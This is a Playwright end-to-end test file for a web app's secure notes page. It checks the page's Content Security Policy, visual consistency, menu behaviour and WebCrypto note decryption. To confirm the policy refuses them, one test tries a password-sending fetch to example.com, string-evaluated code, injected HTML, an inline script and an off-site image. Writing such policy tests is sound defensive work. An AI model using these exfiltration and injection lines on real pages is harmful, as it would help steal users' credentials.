"""The secure layout and the encryption of notes in a real browser (issue #468): nothing comes from another
site, what the policy forbids is really refused, the page looks like the others, and WebCrypto opens
the fixed vectors. The page is `secure_page_demo.py`."""

import json
from pathlib import Path

import pytest
from playwright.sync_api import Page, expect

from apps.web import build_css
from tests_e2e.conftest import ReceiptsServer

VECTORS = json.loads(
    (Path(__file__).parents[1] / 'apps/notes/tests/crypto_vectors.json').read_text()
)
RECORD_VIOLATIONS = """
    window.violations = [];
    document.addEventListener('securitypolicyviolation', (e) => window.violations.push(e.effectiveDirective));
"""


@pytest.fixture(scope='module', autouse=True)
def _stylesheet():
    build_css.build_missing()


@pytest.fixture
def secure(page: Page, receipts_server: ReceiptsServer) -> Page:
    """The demo page, signed in, with every request and policy violation recorded."""
    receipts_server.login(page)
    page.add_init_script(RECORD_VIOLATIONS)
    page.goto(f'{receipts_server.url}/__e2e__/secure/')
    return page


def test_it_loads_only_this_site_and_breaks_none_of_its_own_rules(
    page: Page, receipts_server: ReceiptsServer
):
    receipts_server.login(page)
    page.add_init_script(RECORD_VIOLATIONS)
    requests: list[str] = []
    errors: list[str] = []
    page.on('request', lambda request: requests.append(request.url))
    page.on('requestfailed', lambda request: errors.append(request.url))
    page.on('console', lambda m: errors.append(m.text) if m.type == 'error' else None)
    page.on('pageerror', lambda error: errors.append(str(error)))

    page.goto(f'{receipts_server.url}/__e2e__/secure/', wait_until='networkidle')
    page.locator('summary[aria-label="Account menu"]').click()

    assert len(requests) > 8
    assert [url for url in requests if not url.startswith(f'{receipts_server.url}/')] == []
    assert errors == [] and page.evaluate('window.violations') == []
    assert page.evaluate("document.fonts.check('16px Figtree')")
    assert page.evaluate('document.fonts.check(\'900 16px "Font Awesome 7 Free"\')')


def test_what_the_policy_forbids_is_refused(secure: Page):
    result = secure.evaluate(
        """async () => {
            const tried = {};
            const attempt = async (name, run) => {
                try { await run(); tried[name] = 'allowed'; } catch (e) { tried[name] = 'refused'; }
            };
            await attempt('send elsewhere', () => fetch('https://example.com/?password=x'));
            await attempt('text run as code', () => new Promise((yes, no) => {
                // Not `eval`: the debugging channel this test speaks through is exempt from that rule
                // while it evaluates. A timer runs later, as the page itself.
                try { setTimeout('window.evaluated = true', 0); } catch (e) { no(e); }
                setTimeout(() => (window.evaluated ? yes() : no()), 50);
            }));
            await attempt('html from text', () => { document.body.insertAdjacentHTML('beforeend', '<b>x</b>'); });
            const inline = document.createElement('script');
            try { inline.text = 'window.ran = true'; document.head.append(inline); } catch (e) { /* refused earlier */ }
            const image = new Image();
            await attempt('image elsewhere', () => new Promise((yes, no) => {
                image.onload = yes; image.onerror = no; image.src = 'https://example.com/x.png';
            }));
            tried['inline script'] = window.ran ? 'allowed' : 'refused';
            return tried;
        }"""
    )
    assert len(result) == 5 and [name for name in result if result[name] != 'refused'] == []
    assert {'connect-src', 'img-src'} <= set(secure.evaluate('window.violations'))


def test_the_header_looks_like_the_other_pages(secure: Page, receipts_server: ReceiptsServer):
    measure = """() => {
        const look = (selector) => {
            const el = document.querySelector(selector);
            const box = el.getBoundingClientRect();
            const s = getComputedStyle(el);
            return [Math.round(box.x), Math.round(box.y), Math.round(box.width), Math.round(box.height),
                    s.color, s.backgroundColor, s.fontSize, s.fontFamily.split(',')[0], s.borderRadius];
        };
        return Object.fromEntries(['header', 'header nav a', '#product-nav a:nth-of-type(3)', 'footer', 'footer a']
            .map((selector) => [selector, look(selector)]));
    }"""
    for scheme in ('light', 'dark'):
        secure.emulate_media(color_scheme=scheme)
        secure.goto(f'{receipts_server.url}/__e2e__/secure/', wait_until='networkidle')
        ours = secure.evaluate(measure)
        secure.goto(f'{receipts_server.url}/feedback/', wait_until='networkidle')
        theirs = secure.evaluate(measure)
        for selector in ours:
            place, look = slice(0, 4), slice(4, None)
            # The icons come from another version of Font Awesome, a pixel or two wider or narrower
            # each, which adds up along the row; the footer's place follows the page's height.
            if not selector.startswith('footer'):
                for mine, other in zip(ours[selector][place], theirs[selector][place], strict=True):
                    assert abs(mine - other) <= 12, (scheme, selector, ours, theirs)
            assert ours[selector][look] == theirs[selector][look], (scheme, selector)


def test_the_menu_and_a_form_work_without_the_usual_scripts(secure: Page):
    button = secure.locator('summary[aria-label="Account menu"]')
    settings = secure.locator('#account-menu a', has_text='Settings')
    expect(settings).to_be_hidden()
    button.click()
    expect(settings).to_be_visible()
    secure.keyboard.press('Escape')
    expect(settings).to_be_hidden()
    expect(button).to_be_focused()
    button.click()
    secure.locator('#heading').click()
    expect(settings).to_be_hidden()
    expect(secure.locator('#off')).to_be_hidden()  # `hidden` wins over a display class

    secure.click('#post')
    expect(secure.get_by_role('status')).to_contain_text('Posted.')


def test_the_browser_opens_the_fixed_vectors_and_its_own(secure: Page):
    opened = secure.evaluate(
        """async (vectors) => {
            const out = [];
            for (const v of vectors) {
                const key = await NoteCrypto.open(v.wrapped, v.password);
                out.push(await NoteCrypto.decryptText(key, v.encrypted));
            }
            const key = await NoteCrypto.newNoteKey();
            const {wrapped} = await NoteCrypto.protect(key, 'a new password');
            const stored = await NoteCrypto.encryptText(key, 'fresh \\u{1F511}');
            const again = await NoteCrypto.open(JSON.parse(JSON.stringify(wrapped)), 'a new password');
            out.push(await NoteCrypto.decryptText(again, stored));
            try { await NoteCrypto.open(wrapped, 'nope'); } catch (e) { out.push(e.name); }
            return out;
        }""",
        VECTORS,
    )
    assert opened == [*(v['text'] for v in VECTORS), 'fresh \U0001f511', 'WrongPassword']
